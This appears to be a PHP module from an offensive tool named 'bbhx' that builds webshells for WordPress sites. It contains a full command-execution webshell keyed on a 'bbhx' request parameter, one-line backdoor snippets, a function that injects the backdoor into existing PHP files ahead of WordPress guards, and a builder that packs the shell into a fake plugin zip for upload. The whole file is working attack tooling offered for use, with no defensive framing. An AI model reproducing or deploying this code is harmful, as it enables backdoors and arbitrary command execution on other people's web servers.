<?php
/**
 * bbhx — shell
 * payload webshell + builder zip (plugin/revslider) + editor snippet
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ shell payload
function shell_code() {
    return <<<'PHP'
<?php
/**
 * bbhx webshell — pakai: ?bbhx=<command> atau POST bbhx=<command>
 */
if (isset($_GET['bbhx']) || isset($_POST['bbhx'])) {
    $cmd = isset($_GET['bbhx']) ? $_GET['bbhx'] : $_POST['bbhx'];
    header('Content-Type: text/plain; charset=utf-8');
    $out = null;
    if (function_exists('shell_exec')) { $out = @shell_exec($cmd . ' 2>&1'); }
    if ($out === null && function_exists('exec')) { $o = []; @exec($cmd . ' 2>&1', $o); $out = implode("\n", $o); }
    if ($out === null && function_exists('system')) { ob_start(); @system($cmd . ' 2>&1'); $out = (string) ob_get_clean(); }
    if ($out === null && function_exists('passthru')) { ob_start(); @passthru($cmd . ' 2>&1'); $out = (string) ob_get_clean(); }
    if ($out === null && function_exists('popen')) {
        $fh = @popen($cmd . ' 2>&1', 'r');
        if ($fh) { $out = ''; while (!feof($fh)) { $out .= (string) fread($fh, 4096); } pclose($fh); }
    }
    if ($out === null || $out === false) $out = '[bbhx] semua exec function disabled';
    echo $out;
    exit;
}
PHP;
}

function editor_inline_snippet() {
    return <<<'PHP'
 if (isset($_GET['bbhx'])) { $c = $_GET['bbhx']; header('Content-Type: text/plain'); if (function_exists('shell_exec')) { echo shell_exec($c . ' 2>&1'); } elseif (function_exists('system')) { system($c . ' 2>&1'); } exit; }

PHP;
}

/** sisipkan snippet setelah tag <?php pertama (biar tetap jalan walau ada guard ABSPATH / panggil fungsi WP) */
function inject_snippet($content) {
    $snippet = editor_inline_snippet();
    if (!preg_match('/<\?php\b/i', $content, $m, PREG_OFFSET_CAPTURE)) {
        return $content . "\n<?php" . $snippet . "?>\n";
    }
    $pos = $m[0][1] + strlen('<?php');
    $rest = substr($content, $pos);
    if (preg_match('/^\s*declare\s*\([^)]*\)\s*;/i', $rest, $dm)) $pos += strlen($dm[0]);
    return substr($content, 0, $pos) . $snippet . substr($content, $pos);
}

function editor_snippet() {
    return <<<'PHP'

<?php if (isset($_GET['bbhx'])) { $c = $_GET['bbhx']; header('Content-Type: text/plain'); if (function_exists('shell_exec')) { echo shell_exec($c . ' 2>&1'); } elseif (function_exists('system')) { system($c . ' 2>&1'); } exit; } ?>
PHP;
}

function local_shell_file() {
    $f = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_shell.php';
    file_put_contents($f, shell_code());
    return $f;
}

function zip_store_manual($zipPath, array $files) {
    $local = ''; $central = ''; $offset = 0;
    foreach ($files as $f) {
        list($name, $data) = $f;
        $crc = sprintf('%08X', crc32($data));
        $len = strlen($data);
        $local .= "\x50\x4b\x03\x04"
            . pack('v', 20) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', $crc) . pack('V', $len) . pack('V', $len)
            . pack('v', strlen($name)) . pack('v', 0)
            . $name . $data;
        $central .= "\x50\x4b\x01\x02"
            . pack('v', 20) . pack('v', 20) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', $crc) . pack('V', $len) . pack('V', $len)
            . pack('v', strlen($name)) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
            . pack('V', 0) . pack('V', $offset)
            . $name;
        $offset += 30 + strlen($name) + $len;
    }
    $eocd = "\x50\x4b\x05\x06"
        . pack('v', 0) . pack('v', 0) . pack('v', count($files)) . pack('v', count($files))
        . pack('V', strlen($central)) . pack('V', strlen($local)) . pack('v', 0);
    return file_put_contents($zipPath, $local . $central . $eocd) !== false;
}

function plugin_zip_file() {
    $code = preg_replace('/^\s*<\?php\s*/', '', shell_code(), 1); // buang tag open (file plugin sudah punya)
    $main = "<?php\n/**\n * Plugin Name: BBHX Shell\n * Description: bbhx webshell (generated)\n * Version: 1.0\n * Author: bbhx\n */\n" . $code;
    $zipPath = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_plugin.zip';
    if (class_exists('ZipArchive')) {
        @unlink($zipPath);
        $tmpDir = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_plugin_src';
        @mkdir($tmpDir, 0777, true);
        file_put_contents($tmpDir . DIRECTORY_SEPARATOR . 'bbhxshell.php', $main);
        $z = new ZipArchive();
        $z->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE);
        $z->addFile($tmpDir . DIRECTORY_SEPARATOR . 'bbhxshell.php', 'bbhxshell/bbhxshell.php');
        $z->close();
    } else {
        zip_store_manual($zipPath, [['bbhxshell/bbhxshell.php', $main]]);
    }
    return $zipPath;
}


